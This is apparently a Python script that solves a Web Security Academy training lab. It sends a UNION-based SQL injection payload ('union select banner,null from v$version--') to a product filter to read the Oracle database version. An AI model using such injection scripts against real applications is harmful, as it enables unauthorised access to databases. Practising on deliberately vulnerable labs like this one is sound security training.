import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def exploit_sqli(url, payload):
    target_url = url.rstrip("/") + "/filter"
    params = {"category": payload}
    headers = {"Cookie": "session=ZrGIQUKuHaWTbo3tbfyhdikzMXn07gKq"}
    r = requests.get(target_url, params=params, headers=headers, verify=False, timeout=20)
    print("[*] 状态码:", r.status_code)

    if r.status_code != 200:
        return False
    if "Internal Server Error" in r.text:
        return False
    if "widgetcontainer-lab-status is-solved" in r.text:
        return True
    main = r.text.split('<section class="maincontainer">')[-1]
    if "Oracle Database" in main and "NLSRTL" in main:
        return True
    return False
if __name__=="__main__":
    try:
        url=sys.argv[1]
        payload=sys.argv[2]
    except IndexError:
        print(f"[-] Usage: {sys.argv[0]} <url> <payload>")
        print(f"[-] Example: {sys.argv[0]} http://xxxx.web-security-academy.net\"Te"
              f"ch gifts' union select banner,null from v$version--\"")
        sys.exit(1)
    if exploit_sqli(url,payload):
        print("[+]SQL注入成功！成功获取Oracle数据库版本。")
    else:
        print("[-]注入失败。 ")
